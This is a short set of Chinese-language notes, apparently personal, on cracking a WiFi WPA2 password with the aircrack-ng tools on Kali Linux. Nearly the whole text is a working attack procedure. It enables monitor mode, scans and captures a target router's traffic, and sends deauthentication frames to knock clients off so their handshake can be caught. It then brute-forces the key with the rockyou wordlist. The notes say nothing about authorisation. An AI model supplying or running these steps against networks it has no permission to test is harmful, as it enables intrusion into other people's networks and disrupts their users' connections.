- 先将无线网卡插入Kali Linux，输入iwconfig命令查看得到，网卡名为wlan0

- 排除影响进行无线实验的因素

  ​	service network-manager stop

  ​	airmon-ng check kill

- 启动monitor模式

  ​	airman-ng start wlan0

- 抓包（扫描wifi）

  ​	airodump-ng wlan0mon

- 针对要破解的WiFi重新开启监听记录

  ​	 airodump-ng -w 文件名 --bssid [路由器的MAC地址] -c [监听频道CH] wlan0mon

- 打开另一个shell窗口运行(强制断开连接到路由器的设备，以便在它再次连接时捕获它的认证包)

  ​	aireplay-ng -0 1 -a [路由器的MAC地址] -c [客户端的MAC地址] wlan0mon

- 跑包测试加密的无线密码

  ​	aircrack-ng -w [准备好的密码字典] [捕获到的数据包 .cap后缀的]

- Kali中几个常用的字典文件的位置：

  ​	/usr/share/john/password.lst

  ​	/usr/share/wfuzz/wordlist

  ​	/usr/share/wordlists

  ​	/usr/share/wordlists/rockyou.txt.gz

- 破解例子

  ​	/usr/share/wordlists/ && gunzip rockyou.txt.gz

  ​	aircrack-ng -w /usr/share/wordlists/rockyou.txt wpa2-01.cap

- 等待跑包吧。。